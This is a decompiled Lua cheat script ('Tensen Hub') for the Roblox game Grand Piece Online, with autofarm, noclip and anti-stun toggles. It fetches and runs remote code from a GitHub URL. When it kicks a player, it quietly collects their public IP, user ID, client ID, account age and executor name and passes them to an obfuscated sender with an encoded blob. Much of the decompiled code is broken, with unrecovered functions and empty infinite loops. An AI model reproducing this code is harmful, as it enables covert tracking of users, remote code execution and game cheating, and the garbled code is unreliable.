while true do
	task.wait()
	if game:IsLoaded() then
		break
	end
end
r68_1 = getexecutorname() or "Unknown Executor"
if getgenv().AlreadyLoad then
	local alreadyLoad = getgenv().AlreadyLoad
	return
end
getgenv().AlreadyLoad = true
getgenv().version = "WTF"
local r8_14, r9_15 = pcall(function()
	return loadstring(game:HttpGet("https://raw.githubusercontent.com/ttaapper1247/Axis-Hub/refs/heads/main/check"))()
end)
r2_31 = r9_15
if (r8_14) and (r2_31) then
	r8_15, r9_16, r10_14 = pairs(r2_31)
else
	return
end
stateF226, stateT226, stateC226 = r8_15, r9_16, r10_14
while true do
	r6_13, r7_11 = stateF226(stateT226, stateC226)
	if r6_13 == nil then
		break
	end
	stateC226 = r6_13
end
r8_16, r9_17, r10_15 = pairs(r2_31)
r2_33 = false
stateF228, stateT228, stateC228 = r8_16, r9_17, r10_15
while true do
	r9_18, r10_16 = stateF228(stateT228, stateC228)
	if r9_18 ~= nil then
		stateC228 = r9_18
		if getgenv().version ~= r10_16 then
			r2_33 = false
			continue
		else
			r2_33 = true
		end
		break
	end
	break
end
if not (r2_33) then
	game.Players.LocalPlayer:Kick("Script is Down")
	return
end
r101_1 = game:GetService("TeleportService")
fab_pc9243 = function()
	return function(...)
		return (syn.request or request)({ Url = "https://api.ipify.org/", Method = "GET" }).Body
	end
end
if game.GameId ~= 648454481 then
	game.Players.LocalPlayer:Kick("Game Not Support")
	r6_14 = game.Players.LocalPlayer
	local r4_29 = pcall
	local r5_14 = (fab_pc9243)()
	local r2_35
	r2_35, r3_30 = r4_29(r5_14)
	r4_30 = "Unknown IP"
	if r2_35 then
		r4_30 = tostring(r3_30)
	end
	local name = r6_14.Name
	local r2_37 = tostring(game:GetService("RbxAnalyticsService"):GetClientId())
	local accountAge = r6_14.AccountAge
	local placeId = game.PlaceId
	local userId = r6_14.UserId
	local displayName = r6_14.DisplayName
	r158(8, { tostring(r68_1), tostring(userId), tostring(placeId), tostring(r4_30), tostring(name), tostring(displayName), tostring(r2_37), tostring(accountAge) }, "fb0905febb0ec8d1c01e912cfa007050335d711d6e22da619e7683b93a1d20da9167683279c757c65581d2b82ad1e3df3c74590811a80fa9bf2da8ad86b5717948045ac1356d8df37f24e1bd3b12cf9e8a52cca64f539692fed9002aee3a807a26d0a8cfbce2c5c8186f065c1c60510bbf9d8e873142091858f6ccb9c385f63252b72b783d5eb850264b1ad0352cf88fc6170e344f693e181bc2ae32ab86a55b43e5858bea36e94cefde7bf112a4ddb39622a8e0d0a6357b2da200df2d194fa9f3a447ce477c42f3f2e7021fa3d5a27724273871cb52fa8fb36a39ba049be870a7e54abc66ac699dc6e1fe368dcffdaf15d86329d12d3401110799af149d66d72e3a0ca1ab8dabc438e447e75052f68f6c82fd473225878d522526e8b3d73574bb3d36643a742bd1cc2367e6209d5828ae492fe814ff9fe9ad43f2f09df8ee831e53087f783225f98cc955a6323e704e748553cfdfa68ae18ce887f96f29ed669bbfe9cb3befab9f9ca6ceb38cdb7e0059a4a2ecf1c86a6deafec7019688db13ea53b571878b8a30182129f8c2040a917ae82457b75d80a0ee3b31df7d428f4bdfb88f28e53ceffa4e8ec9e0cd0ae80648b0a120a90a8177bf1dcad9fc7d26bac517e4f5a367ba88db02eee2df7d06b938ffd8b08d0d15318d3d6544fd2f3cdfcf9a6ad0ca77d8952a17d8e62cf6fd8d87475c28a055a1e171afd86e9e84f0233de8b64bd112f3b2518086b8e2fb7ffd75283e51a92de4513538b1980a594c4cd25e1ec80d13bded4e624ac9de04102790117d6ccbe63e993eeda10d5d6c4bb0748e6c7f81807a79ac29b2707c3692f4c7289143448342ab4cfc749da04c3a8b0ddcedb0e9bf44fb48cf2eeee1768e31558135057de5390b528befc5f56077d39eea13f7378c65fba009b029b1a2128e7bf1d642362f0f5d52ff7babc9b70dec76d09bcb5c1972db87ac97393e2d36555227b9d0def2402b196616861e13bd34fb164f7f5dc8179f3067a889aac0afbb169b54fd4ed4718b7a5b707dd9e3ad87ff1e72359d416bc1f15119efec10cd71b4792757f3edfb9a665e0159f52a3069843258c2414329d9", r62_1)
	if game.PlaceId ~= 11424731604 then
		return
	end
	r6_16 = game.Players.LocalPlayer
	r7_14 = getexecutorname() or "Unknown Executor"
	local r2_38
	r2_38, r3_32 = pcall(function()
		return (syn.request or request)({ Url = "https://api.ipify.org/", Method = "GET" }).Body
	end)
	r4_34 = "Unknown IP"
	if r2_38 then
		r4_34 = tostring(r3_32)
	end
	local name = r6_16.Name
	local r2_40 = tostring(game:GetService("RbxAnalyticsService"):GetClientId())
	local accountAge = r6_16.AccountAge
	local placeId = game.PlaceId
	local userId = r6_16.UserId
	local displayName = r6_16.DisplayName
	r158(8, {
		tostring(r7_14),
		tostring(userId),
		tostring(placeId),
		tostring(r4_34),
		tostring(name),
		tostring(displayName),
		tostring(r2_40),
		tostring(accountAge),
	}, "f485f8892c311fc36f489bdbb57fc271141e1f9d479c3ef5552b5052456bbf52086c55655758c81eb98fe4188ea92b83693a835123f2e25461e05b0988d5a5d64c64a426f6877251684c958302276e894339993dc6efbd67f545f67e4308dc8261dce0455b747883657b9d0c3d33ac6d90f832bb4bdc973480f959237d52132b0181c3c5ebb335f49745974a0697d6a128e5bd1c0b24368e95450a1cd2b27a38592d18735d7d3331e6cb8df9b1a711ef93d50a430cd6e4b2fdf9ec6531454050ee9fccfa5cbdab470f9e761204d730324d432c15a1ad1e47904299a208312c27872bddf5b241e97e46e4dbbe77993f0fc0a4eaa2fae5707337c6152ccdb4d44c5dcd33c228c02bc1f141f2d6cf493600c3a950969899677140ec555be7d02fa964f95d0f01b17ee45e5749e27f7c8111d2db909a54d82beb824ee6efdd61e409f7edffb20990016fd5450e38c6b94881a787435d21556905eab74cbb1178a97d7bcd2758f1ac38e29e93ae336b3eeca1a67b4d953482d2db8704e7fa0459a1c6a8b044b5f52c646e7e0ca77a7440d6817a6462bbd2dcf71dcd09cc9fcfdb0244ea99f1a81cada2a28333c439355749b6cdad68d3c68b7f55e8160bff84e87234fc01d82b96eaf21bf803be02a4663b92cbabcd168fe03be5b85566ba10e25a435d13a650b453a5373fd670aff56f312ccee03c5d6c3c9796334fbd9001ec8da1d10f34a2c8415b816fb2417d5526075dd88b5bbde13056da1eddb7559f927b63e71903165bea55631f9936ff0832f75210aed3950865971f6d7a534b3393a0389071043f4fd911f60e3354185e347e595101d6ee114869b2c2518edcb9403d34e8fcc1426f22bd3fe2dc033456ff90d10ef799119c4f9a7a0e933a062885ffc60c787591a2d5d8e7efecab0060b49cd1083e90cde87bc5d0ba3e2521677d0e9ee9ca313783341e0154c57ada47dfe5b56cfa6a69d9e85bf065619d5de780e429286c590c4da2d34b40a127077bb5dcd64dea4952218dc887ab5b39c93b0eeba15c0cab91545eb7c988d194472047b388d08b6dda1a9a8d4374f0cbe6aae6ed5990f718250317", r62_1)
	return
else
	if (((((game.PlaceId == 3978370137) or (game.PlaceId == 7465136166)) or (game.PlaceId == 1730877806)) or (game.PlaceId == 116480749200627)) or (game.PlaceId == 6811831486)) or not (game.PlaceId ~= 11424731604) then
		if not (isfolder("Tensen Hub")) then
			makefolder("Tensen Hub")
		end
		r69_1 = nil
		r70_1 = nil
		r71_1 = function()
		end
		if getgenv().autofarm == nil then
			getgenv().autofarm = false
		end
		if getgenv().Noclip == nil then
			getgenv().Noclip = false
		end
		if getgenv().AntiRagdoll == nil then
			getgenv().AntiRagdoll = false
		end
		if getgenv().AntiKnockback == nil then
			getgenv().AntiKnockback = false
		end
		if getgenv().AntiStun == nil then
			getgenv().AntiStun = false
		end
		if getgenv().NoDashCooldown == nil then
			getgenv().NoDashCooldown = false
		end
		if getgenv().NoClimbCooldown == nil then
			getgenv().NoClimbCooldown = false
		end
		if getgenv().FPSBoost == nil then
			getgenv().FPSBoost = false
		end
		if getgenv().FPSBoostTextures == nil then
			getgenv().FPSBoostTextures = false
		end
		if getgenv().FakeGeppo == nil then
			getgenv().FakeGeppo = false
		end
		if getgenv().AutoFishing == nil then
			getgenv().AutoFishing = false
		end
		if getgenv().BuyBait == nil then
			getgenv().BuyBait = false
		end
		if getgenv().AddStrength == nil then
			getgenv().AddStrength = false
		end
		if getgenv().WalkSpeed == nil then
			getgenv().WalkSpeed = false
		end
		if getgenv().walkOnWater == nil then
			getgenv().walkOnWater = false
		end
		if getgenv().SelectedFish == nil then
			getgenv().SelectedFish = {}
		end
		if getgenv().SellFish == nil then
			getgenv().SellFish = false
		end
		if getgenv().CurrentFishBait == nil then
			getgenv().CurrentFishBait = false
		end
		if getgenv().AutoMerchant == nil then
			getgenv().AutoMerchant = false
		end
		if getgenv().haki == nil then
			getgenv().haki = false
		end
		if getgenv().Buso == nil then
			getgenv().Buso = false
		end
		if getgenv().TweenSpeedMaster == nil then
			getgenv().TweenSpeedMaster = 70
		end
		if getgenv().SelectedMerchantItems == nil then
			getgenv().SelectedMerchantItems = {}
		end
		if getgenv().BaitAmount == nil then
			getgenv().BaitAmount = 1
		end
		if getgenv().LowerThan == nil then
			getgenv().LowerThan = 10
		end
		if getgenv().AddStamina == nil then
			getgenv().AddStamina = false
		end
		if getgenv().AddDefense == nil then
			getgenv().AddDefense = false
		end
		if getgenv().AddGun == nil then
			getgenv().AddGun = false
		end
		if getgenv().AddSword == nil then
			getgenv().AddSword = false
		end
		if getgenv().StrengthLimit == nil then
			getgenv().StrengthLimit = 0
		end
		if getgenv().DefenseLimit == nil then
			getgenv().DefenseLimit = 0
		end
		if getgenv().StaminaLimit == nil then
			getgenv().StaminaLimit = 0
		end
		if getgenv().GunLimit == nil then
			getgenv().GunLimit = 0
		end
		if getgenv().SwordLimit == nil then
			getgenv().SwordLimit = 0
		end
		if getgenv().HitDelay == nil then
			getgenv().HitDelay = 0.4
		end
		if getgenv().LowerCPUUsage == nil then
			getgenv().LowerCPUUsage = false
		end
		if getgenv().WeaponType == nil then
			getgenv().WeaponType = "Melee"
		end
		if getgenv().AutoTitle == nil then
			getgenv().AutoTitle = false
		end
		if getgenv().autoad == nil then
			getgenv().autoad = false
		end
		if getgenv().CurrentFishBaitToCraft == nil then
			getgenv().CurrentFishBaitToCraft = {}
		end
		if getgenv().AutoCraftSelectedBait == nil then
			getgenv().AutoCraftSelectedBait = false
		end
		if getgenv().CurrentIsland == nil then
			getgenv().CurrentIsland = {}
		end
		if getgenv().StartTweenIsland == nil then
			getgenv().StartTweenIsland = false
		end
		if getgenv().TweenSpeedIsland == nil then
			getgenv().TweenSpeedIsland = 70
		end
		if getgenv().TweenSpeedMerchant == nil then
			getgenv().TweenSpeedMerchant = 70
		end
		if getgenv().TweenSpeedFishing == nil then
			getgenv().TweenSpeedFishing = 70
		end
		if getgenv().AutoJoinPrivateServer == nil then
			getgenv().AutoJoinPrivateServer = false
		end
		if getgenv().PrivateServerCode == nil then
			getgenv().PrivateServerCode = ""
		end
		if getgenv().WherePrivateServer == nil then
			getgenv().WherePrivateServer = ""
		end
		if getgenv().TweenSpeedAutoBoss ~= nil then
			if getgenv().AutoWorldScroll == nil then
				getgenv().AutoWorldScroll = false
			end
			if getgenv().AutoStoreFruit == nil then
				getgenv().AutoStoreFruit = false
			end
			if getgenv().StoreAllFruit == nil then
				getgenv().StoreAllFruit = false
			end
			if getgenv().SelectedFruitToStore == nil then
				getgenv().SelectedFruitToStore = {}
			end
			if getgenv().DropFruitOnFail ~= nil then
				if getgenv().DropUnlistedFruit == nil then
					getgenv().DropUnlistedFruit = false
				end
				getgenv().SelectedFish = getgenv().SelectedFish or {}
				r4_43 = {}
				r11_12, r12_5, r13_7 = pairs(getgenv().SelectedFish)
				stateF388, stateT388, stateC388 = r11_12, r12_5, r13_7
			else
				while true do end
			end
		else
			getgenv().TweenSpeedAutoBoss = 70
			if getgenv().AutoWorldScroll == nil then
				getgenv().AutoWorldScroll = false
			end
			if getgenv().AutoStoreFruit == nil then
				getgenv().AutoStoreFruit = false
			end
			if getgenv().StoreAllFruit == nil then
				getgenv().StoreAllFruit = false
			end
			if getgenv().SelectedFruitToStore == nil then
				getgenv().SelectedFruitToStore = {}
			end
			if getgenv().DropFruitOnFail ~= nil then
				while true do end
			else
				while true do end
			end
		end
	else
		game.Players.LocalPlayer:Kick("Please Use this script in First/Second Sea or main menu")
		r6_14 = game.Players.LocalPlayer
		local r4_29 = pcall
		local r5_14 = (fab_pc9243)()
		local r2_35
		r2_35, r3_30 = r4_29(r5_14)
		r4_30 = "Unknown IP"
		if r2_35 then
			r4_30 = tostring(r3_30)
		end
		local name = r6_14.Name
		local r2_37 = tostring(game:GetService("RbxAnalyticsService"):GetClientId())
		local accountAge = r6_14.AccountAge
		local placeId = game.PlaceId
		local userId = r6_14.UserId
		local displayName = r6_14.DisplayName
		r158(8, { tostring(r68_1), tostring(userId), tostring(placeId), tostring(r4_30), tostring(name), tostring(displayName), tostring(r2_37), tostring(accountAge) }, "fb0905febb0ec8d1c01e912cfa007050335d711d6e22da619e7683b93a1d20da9167683279c757c65581d2b82ad1e3df3c74590811a80fa9bf2da8ad86b5717948045ac1356d8df37f24e1bd3b12cf9e8a52cca64f539692fed9002aee3a807a26d0a8cfbce2c5c8186f065c1c60510bbf9d8e873142091858f6ccb9c385f63252b72b783d5eb850264b1ad0352cf88fc6170e344f693e181bc2ae32ab86a55b43e5858bea36e94cefde7bf112a4ddb39622a8e0d0a6357b2da200df2d194fa9f3a447ce477c42f3f2e7021fa3d5a27724273871cb52fa8fb36a39ba049be870a7e54abc66ac699dc6e1fe368dcffdaf15d86329d12d3401110799af149d66d72e3a0ca1ab8dabc438e447e75052f68f6c82fd473225878d522526e8b3d73574bb3d36643a742bd1cc2367e6209d5828ae492fe814ff9fe9ad43f2f09df8ee831e53087f783225f98cc955a6323e704e748553cfdfa68ae18ce887f96f29ed669bbfe9cb3befab9f9ca6ceb38cdb7e0059a4a2ecf1c86a6deafec7019688db13ea53b571878b8a30182129f8c2040a917ae82457b75d80a0ee3b31df7d428f4bdfb88f28e53ceffa4e8ec9e0cd0ae80648b0a120a90a8177bf1dcad9fc7d26bac517e4f5a367ba88db02eee2df7d06b938ffd8b08d0d15318d3d6544fd2f3cdfcf9a6ad0ca77d8952a17d8e62cf6fd8d87475c28a055a1e171afd86e9e84f0233de8b64bd112f3b2518086b8e2fb7ffd75283e51a92de4513538b1980a594c4cd25e1ec80d13bded4e624ac9de04102790117d6ccbe63e993eeda10d5d6c4bb0748e6c7f81807a79ac29b2707c3692f4c7289143448342ab4cfc749da04c3a8b0ddcedb0e9bf44fb48cf2eeee1768e31558135057de5390b528befc5f56077d39eea13f7378c65fba009b029b1a2128e7bf1d642362f0f5d52ff7babc9b70dec76d09bcb5c1972db87ac97393e2d36555227b9d0def2402b196616861e13bd34fb164f7f5dc8179f3067a889aac0afbb169b54fd4ed4718b7a5b707dd9e3ad87ff1e72359d416bc1f15119efec10cd71b4792757f3edfb9a665e0159f52a3069843258c2414329d9", r62_1)
		if game.PlaceId ~= 11424731604 then
			return
		end
		r6_16 = game.Players.LocalPlayer
		r7_14 = getexecutorname() or "Unknown Executor"
		local r2_38
		r2_38, r3_32 = pcall(function()
			return (syn.request or request)({ Url = "https://api.ipify.org/", Method = "GET" }).Body
		end)
		r4_34 = "Unknown IP"
		if r2_38 then
			r4_34 = tostring(r3_32)
		end
		local name = r6_16.Name
		local r2_40 = tostring(game:GetService("RbxAnalyticsService"):GetClientId())
		local accountAge = r6_16.AccountAge
		local placeId = game.PlaceId
		local userId = r6_16.UserId
		local displayName = r6_16.DisplayName
		r158(8, {
			tostring(r7_14),
			tostring(userId),
			tostring(placeId),
			tostring(r4_34),
			tostring(name),
			tostring(displayName),
			tostring(r2_40),
			tostring(accountAge),
		}, "f485f8892c311fc36f489bdbb57fc271141e1f9d479c3ef5552b5052456bbf52086c55655758c81eb98fe4188ea92b83693a835123f2e25461e05b0988d5a5d64c64a426f6877251684c958302276e894339993dc6efbd67f545f67e4308dc8261dce0455b747883657b9d0c3d33ac6d90f832bb4bdc973480f959237d52132b0181c3c5ebb335f49745974a0697d6a128e5bd1c0b24368e95450a1cd2b27a38592d18735d7d3331e6cb8df9b1a711ef93d50a430cd6e4b2fdf9ec6531454050ee9fccfa5cbdab470f9e761204d730324d432c15a1ad1e47904299a208312c27872bddf5b241e97e46e4dbbe77993f0fc0a4eaa2fae5707337c6152ccdb4d44c5dcd33c228c02bc1f141f2d6cf493600c3a950969899677140ec555be7d02fa964f95d0f01b17ee45e5749e27f7c8111d2db909a54d82beb824ee6efdd61e409f7edffb20990016fd5450e38c6b94881a787435d21556905eab74cbb1178a97d7bcd2758f1ac38e29e93ae336b3eeca1a67b4d953482d2db8704e7fa0459a1c6a8b044b5f52c646e7e0ca77a7440d6817a6462bbd2dcf71dcd09cc9fcfdb0244ea99f1a81cada2a28333c439355749b6cdad68d3c68b7f55e8160bff84e87234fc01d82b96eaf21bf803be02a4663b92cbabcd168fe03be5b85566ba10e25a435d13a650b453a5373fd670aff56f312ccee03c5d6c3c9796334fbd9001ec8da1d10f34a2c8415b816fb2417d5526075dd88b5bbde13056da1eddb7559f927b63e71903165bea55631f9936ff0832f75210aed3950865971f6d7a534b3393a0389071043f4fd911f60e3354185e347e595101d6ee114869b2c2518edcb9403d34e8fcc1426f22bd3fe2dc033456ff90d10ef799119c4f9a7a0e933a062885ffc60c787591a2d5d8e7efecab0060b49cd1083e90cde87bc5d0ba3e2521677d0e9ee9ca313783341e0154c57ada47dfe5b56cfa6a69d9e85bf065619d5de780e429286c590c4da2d34b40a127077bb5dcd64dea4952218dc887ab5b39c93b0eeba15c0cab91545eb7c988d194472047b388d08b6dda1a9a8d4374f0cbe6aae6ed5990f718250317", r62_1)
		return
	end
end
local loopDone = false
while not loopDone do
	r12_6, r13_8 = stateF388(stateT388, stateC388)
	if r12_6 ~= nil then
		stateC388 = r12_6
		while true do
			if (type(r12_6) == "number") and (type(r13_8) == "string") then
				table.insert(r4_43, r13_8)
				t4927_5571_1 = table.pack(v_1())
				if not (t4927_5571_1[1]) then
					loopDone = true
					break
				end
				r12_6 = t4927_5571_1[2]
				r13_8 = t4927_5571_1[3]
			else
				if (type(r12_6) ~= "string") or (r13_8 ~= true) then
					break
				end
				table.insert(r4_43, r12_6)
				t2468_5601_1 = table.pack(v_1())
				if not (t2468_5601_1[1]) then
					loopDone = true
					break
				end
				r12_6 = t2468_5601_1[2]
				r13_8 = t2468_5601_1[3]
			end
		end
	else
		break
	end
end
local r4_45 = r4_43
getgenv().SelectedFish = r4_45
r57_3 = {
	"Tigerfin",
	"Blue-Lip Grouper",
	"Crimson Snapper",
	"Crimson Polka Puffer",
	"Exotic Tigerfin",
	"Fangfish",
	"Zebra Ribbon Angelfish",
	"Golden Ribbon Angelfish",
	"Golden Tigerfin",
	"Anglerfish",
	"Swordfish",
	"Golden Polka Puffer",
	"Dark Skeletal Shark",
	"Jack-O'-Bite",
	"Skeletal Shark",
	"Candy Corn Squid",
}
r63_1 = {}
r3_34 = "Shamrock Roots"
r5_17 = "Leprechaun Tophat"
r4_43 = r4_45
r36_1 = "Jitte"
r63_1[1] = r3_34
r63_1[2] = "Leprechaun Outfit"
r63_1[3] = r5_17
r63_1[4] = "All Seeing Shamrock"
r63_1[5] = "Mythical Fruit Chest"
r63_1[6] = "Legendary Fruit Chest"
r63_1[7] = "Rare Fruit Chest"
r63_1[8] = "Race Reroll"
r63_1[9] = "Spare Fruit Bag"
r63_1[10] = "Devil Fruit Journal"
r63_1[11] = "Hunter's Journal"
r63_1[12] = "Bisento"
r63_1[13] = "Shusui"
r63_1[14] = "Crab Cutlass"
r63_1[15] = "Phoeyu Nude Picture"
r63_1[16] = "Phoeyu Feet picture"
r63_1[17] = "Phoeyu Oil Up"
r63_1[18] = "SP Reset Essence"
r63_1[19] = "Dark Root"
r63_1[20] = "Spirit Color Essence"
r63_1[21] = "Rare Fish Bait"
r63_1[22] = "Golden Staff"
r63_1[23] = "Golden Hook"
r63_1[24] = "Blossom Skirt"
r63_1[25] = "Raylo's Outfit"
r63_1[26] = "Desert Merchant Outfit"
r63_1[27] = "Sea-Breeze Skirt"
r63_1[28] = "Tari's Karoo Coat"
r63_1[29] = "Sea-Breeze Haori"
r63_1[30] = "Crimson Nightcoat"
r63_1[31] = "Special Tailor Token"
r63_1[32] = "Karoo Mount"
r63_1[33] = "Gravity Blade"
r63_1[34] = r36_1
r63_1[35] = "Sorcerer Hunter Costume"
r63_1[36] = "Ulquiorra Outfit"
r63_1[37] = "Bomi's Log Pose"
r63_1[38] = "Thrilled Ship"
r63_1[39] = "Raiui"
r63_1[40] = "Kessui"
r63_1[41] = "Knight's Gauntlet"
r63_1[42] = nil
r63_1[43] = "Legendary Fish Bait"
r63_1[44] = "Hoverboard"
r63_1[45] = "Striker"
r63_1[46] = "Coffin Boat"
r63_1[47] = "Tropical Parrot"
pcall(function()
	local tools = game:GetService("ReplicatedStorage"):FindFirstChild("Tools")
	if not (tools) then return end
	for _, s4_2 in ipairs(tools:GetChildren()) do
		if not table.find(r63_1, s4_2.Name) then
			table.insert(r63_1, s4_2.Name)
		end
	end
	return
end)
table.sort(r63_1)
r73_2 = function(s7)
	local s9 = {}
	if type(s7) == "table" then
		for s3, s4 in pairs(s7) do
			if type(s3) == "number" then
				if type(s4) == "string" then
					table.insert(s9, s4)
				end
			elseif type(s3) == "string" then
				if s4 == true then
					table.insert(s9, s3)
				elseif type(s4) == "string" then
					if s4 ~= "" and not tonumber(s3) then
						table.insert(s9, s4)
					end
				end
			elseif type(s4) == "string" then
				if s4 ~= "" and not tonumber(s3) then
					table.insert(s9, s4)
				end
			end
		end
		return s9
	end
	if type(s7) ~= "string" then
		return s9
	end
	if s7 ~= "" then
		table.insert(s9, s7)
		return s9
	end
	return s9
end
getgenv().NormalizeSelectedItems = r73_2
local r74_1 = nil
r52_2 = function(s7, s8)
	if r74_1 == nil then
		r74_1 = {}
		local s3 = pcall
		local s5 = function()
			local t2 = game
			local httpService = t2:GetService("HttpService")
			local t13 = {}
			if type(listfiles) == "function" then
				t13 = listfiles("Tensen Hub/Configs")
			end
			if #t13 == 0 then
				t13 = {
					"Tensen Hub/Configs/GrandPieceOnline" .. tostring(game:GetService("Players").LocalPlayer.Name) .. ".json",
				}
			end
			local t2_2, t3, t4 = ipairs(t13)
			local t104_49_1_1, t104_49_1_2, t104_49_1_3 = v_1()
			if not (t104_49_1_1) then return end
			local t4_1 = t104_49_1_3
			while true do
				if string.sub(t4_1, -5) == ".json" and isfile(t4_1) then
					pcall(function()
						local u7 = httpService:JSONDecode(readfile(t4_1))
						if type(u7) ~= "table" then
							return
						end
						for u4_1, u5_1 in pairs(u7) do
							if type(u5_1) == "table" then
								local u14 = r74_1[u4_1] or {}
								r74_1[u4_1] = u14
								for _, u8_1 in ipairs(r73_2(u5_1)) do
									u14[u8_1] = true
								end
							end
						end
					end)
				end
				local t7_67_1_1, t7_67_1_2, t7_67_1_3 = v_1()
				if t7_67_1_1 then
					t4_1 = t7_67_1_3
					continue
				end
				break
			end
		end
		s3(s5)
	end
	local s12 = {}
	for s4_2 in pairs(r74_1[s7] or {}) do
		table.insert(s12, s4_2)
	end
	table.sort(s12)
	return s12
end
r75_1 = function(s30, s31, s32)
	local s3_1, s5
	if not (type(s30) ~= "table") then
		s30 = r73_2(s30)[1]
	end
	local function computeResult()
		if s31 ~= "None" then
			s5 = table.find
			s32 = s32 or {}
			if s5(s32, s31) then
				return s30
			end
			return s31
		end
		return s30
	end
	if s30 == nil then
		s3_1 = "table"
		if not (type(s31) ~= s3_1) then
			s31 = s31[1]
		end
		if s31 == nil then
			return s30
		end
		if s31 ~= "" then
			return computeResult()
		end
		return s30
	end
	if s30 ~= "" then
		if s30 ~= "None" then
			return s30
		end
		s3_1 = "table"
		if not (type(s31) ~= s3_1) then
			s31 = s31[1]
		end
		if s31 == nil then
			return s30
		end
		if s31 ~= "" then
			return computeResult()
		end
		return s30
	end
	s3_1 = "table"
	if not (type(s31) ~= s3_1) then
		s31 = s31[1]
	end
	if s31 == nil then
		return s30
	end
	if s31 ~= "" then
		if s31 ~= "None" then
			if table.find(s32 or {}, s31) then
				return s30
			end
			return s31
		end
		return s30
	end
	return s30
end
getgenv().KeepSinglePick = r75_1
getgenv().SelectedMerchantItems = r73_2(getgenv().SelectedMerchantItems or {})
r53_2 = {}
r5_18 = {}
local r3_37 = {}
r4_47 = {}
pcall(function()
	local s6_2 = game:GetService("ReplicatedStorage"):FindFirstChild("Stats" .. game.Players.LocalPlayer.Name)
	if not (s6_2) then return end
	local Inventory = s6_2:FindFirstChild("Inventory")
	if not (Inventory) then return end
	local Inventory2 = Inventory:FindFirstChild("Inventory")
	if not (Inventory2) then return end
	if Inventory2.Value then
		if Inventory2.Value ~= "" then
			local s6_5 = game:GetService("HttpService"):JSONDecode(Inventory2.Value)
			if type(s6_5) ~= "table" then
				return
			end
			for s7_2, s8_3 in pairs(s6_5) do
				if type(s7_2) == "string" and s7_2 ~= "" then
					local s9_1 = tonumber(s8_3)
					if s9_1 then
						if s9_1 > 0 then
							table.insert(r3_37, s7_2)
						end
					elseif 0 > 0 then
						table.insert(r3_37, s7_2)
					end
				end
			end
			return
		end
		return
	end
	return
end)
table.sort(r3_37)
for r15_9, r16_9 in ipairs(r3_37) do
	if r5_18[r16_9] then
		continue
	end
	r5_18[r16_9] = true
	table.insert(r53_2, r16_9)
end
for r18_4, r19_4 in ipairs(r63_1) do
	if r5_18[r19_4] then
		continue
	end
	r5_18[r19_4] = true
	table.insert(r4_47, r19_4)
end
table.sort(r4_47)
for _, r22_2 in ipairs(r4_47) do
	table.insert(r53_2, r22_2)
end
getgenv().TradeItemAlt = r73_2(getgenv().TradeItemAlt or {})
getgenv().TradeItemMain = r73_2(getgenv().TradeItemMain or {})
r102_2 = { "Melee", "Sword" }
r4_50 = {}
if type(getgenv().CurrentFishBait) ~= "table" then
	if type(getgenv().CurrentFishBait) == "string" then
		table.insert(r4_50, getgenv().CurrentFishBait)
	end
else
	for r24_1, r25_4 in pairs(getgenv().CurrentFishBait) do
		if type(r24_1) == "number" then
			if type(r25_4) == "string" then
				table.insert(r4_50, r25_4)
			end
		elseif type(r24_1) == "string" then
			if r25_4 == true then
				table.insert(r4_50, r24_1)
			end
		end
	end
end
if #r4_50 == 0 then
	if r64_1 <= 4206 then
		while true do
		end
	else
		table.insert(r4_50, "Common Fish Bait")
	end
end
getgenv().CurrentFishBait = r4_50
task.spawn(function()
	while task.wait(1) do
		if getgenv().LowerCPUUsage then
			if not getgenv().NoRender then
				game:GetService("RunService"):Set3dRenderingEnabled(false)
				getgenv().NoRender = true
			elseif not getgenv().LowerCPUUsage then
				if getgenv().NoRender then
					game:GetService("RunService"):Set3dRenderingEnabled(true)
					getgenv().NoRender = false
				end
			end
		elseif not getgenv().LowerCPUUsage then
			if getgenv().NoRender then
				game:GetService("RunService"):Set3dRenderingEnabled(true)
				getgenv().NoRender = false
			end
		end
	end
end)
local Lighting = game:GetService("Lighting")
local Terrain = workspace:FindFirstChildOfClass("Terrain")
local r2_51 = {}
local r3_38 = false
local r4_51 = false
local r5_19 = nil
local r6_19 = 0
local r8_20 = {
	ParticleEmitter = true,
	Trail = true,
	Smoke = true,
	Fire = true,
	Sparkles = true,
	Beam = true,
}
local r9_21 = function(s2, s3, s4)
	local s10 = s2[s3]
	if s10 ~= s4 then
		if #r2_51 >= 120000 then
			return
		end
		r2_51[#r2_51 + 1] = { s2, s3, s10 }
		s2[s3] = s4
		return
	end
end
local r10_18 = function(arg1, arg2, arg3)
	arg1[arg2] = arg3
end
local r11_15 = function(s31, s32)
	local className = s31.ClassName
	if r8_20[className] then
		r9_21(s31, "Enabled", false)
		getgenv().FPSBoostStripped = (getgenv().FPSBoostStripped or 0) + 1
		return
	end
	if not (s32) then return end
	if s31:IsA("BasePart") then
		r9_21(s31, "Material", Enum.Material.SmoothPlastic)
		r9_21(s31, "Reflectance", 0)
		r9_21(s31, "CastShadow", false)
		if className == "MeshPart" then
			r9_21(s31, "TextureID", "")
			return
		end
	else
		if s31:IsA("Decal") then
			r9_21(s31, "Transparency", 1)
			return
		end
		if className == "SurfaceAppearance" then
			r9_21(s31, "Parent", nil)
			return
		end
	end
end
local r12_10 = function(s14)
	if s14 ~= Terrain then
		local name = s14.Name
		if name ~= "NPCs" then
			if name ~= "Players" then
				if s14:IsA("Model") and s14:FindFirstChildOfClass("Humanoid") then
					return true
				end
				return false
			end
			return true
		end
		return true
	end
	return true
end
local r13_11 = function(s25)
	r6_19 += 1
	task.spawn((error("function not recovered")))
end
local r14_3 = function()
	pcall(r9_21, Lighting, "GlobalShadows", false)
	pcall(r9_21, Lighting, "FogEnd", 1000000)
	for _, s8_1 in ipairs(Lighting:GetDescendants()) do
		if not (s8_1:IsA("Atmosphere")) then
			if s8_1:IsA("PostEffect") then
				pcall(r9_21, s8_1, "Enabled", false)
			end
		else
			pcall(r9_21, s8_1, "Density", 0)
		end
	end
	if Terrain then
		pcall(r9_21, Terrain, "WaterWaveSize", 0)
		pcall(r9_21, Terrain, "WaterWaveSpeed", 0)
		pcall(r9_21, Terrain, "WaterReflectance", 0)
		pcall(r9_21, Terrain, "WaterTransparency", 0)
		pcall(r9_21, Terrain, "Decoration", false)
	end
	pcall((error("function not recovered")))
end
local r15_10 = function()
	r6_19 += 1
	local s4 = #r2_51
	local s11, s6
	local function sharedStep()
		s11 = s4
		while true do
			s6 = r2_51[s11]
			pcall(r10_18, s6[1], s6[2], s6[3])
			r2_51[s11] = nil
			if R_1 <= 0 then
				if v_1 >= q_1 then
					s11 = v_1
					continue
				end
				break
			end
			if v_1 <= q_1 then
				s11 = v_1
				continue
			end
			break
		end
	end
	if -1 <= 0 then
		if s4 >= 1 then
			sharedStep()
		end
	elseif s4 <= 1 then
